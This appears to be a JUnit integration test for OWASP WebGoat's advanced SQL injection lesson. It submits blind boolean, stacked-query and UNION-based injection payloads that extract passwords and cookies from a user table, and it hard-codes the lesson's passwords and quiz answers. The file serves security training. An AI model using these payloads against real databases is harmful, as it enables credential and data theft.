/*
 * SPDX-FileCopyrightText: Copyright © 2019 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.integration;

import java.util.HashMap;
import java.util.Map;
import org.junit.jupiter.api.Test;

public class SqlInjectionAdvancedIntegrationTest extends IntegrationTest {

  @Test
  public void runTests() {
    startLesson("SqlInjectionAdvanced");

    Map<String, Object> params = new HashMap<>();
    params.put("username_reg", "tom' AND substring(password,1,1)='t");
    params.put("password_reg", "password");
    params.put("email_reg", "someone@microsoft.com");
    params.put("confirm_password", "password");
    checkAssignmentWithPUT(webGoatUrlConfig.url("SqlInjectionAdvanced/register"), params, false);

    params.put("username_reg", "tom' AND substring(password,1,1)='a");
    checkAssignmentWithPUT(webGoatUrlConfig.url("SqlInjectionAdvanced/register"), params, true);

    params.clear();
    params.put("username_login", "tom");
    params.put("password_login", "thisisasecretfortomonly");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/login"), params, true);

    params.clear();
    params.put("userid_6a", "'; SELECT * FROM user_system_data;--");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/attack6a"), params, true);

    params.clear();
    params.put(
        "userid_6a",
        "Smith' union select userid,user_name, user_name,user_name,password,cookie,userid from"
            + " user_system_data --");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/attack6a"), params, true);

    params.clear();
    params.put("userid_6b", "passW0rD");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/attack6b"), params, true);

    params.clear();
    params.put(
        "question_0_solution",
        "3");
    params.put("question_1_solution", "2");
    params.put(
        "question_2_solution",
        "1");
    params.put(
        "question_3_solution",
        "2");
    params.put(
        "question_4_solution",
        "3");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/quiz"), params, true);

    checkResults("SqlInjectionAdvanced");
  }
}
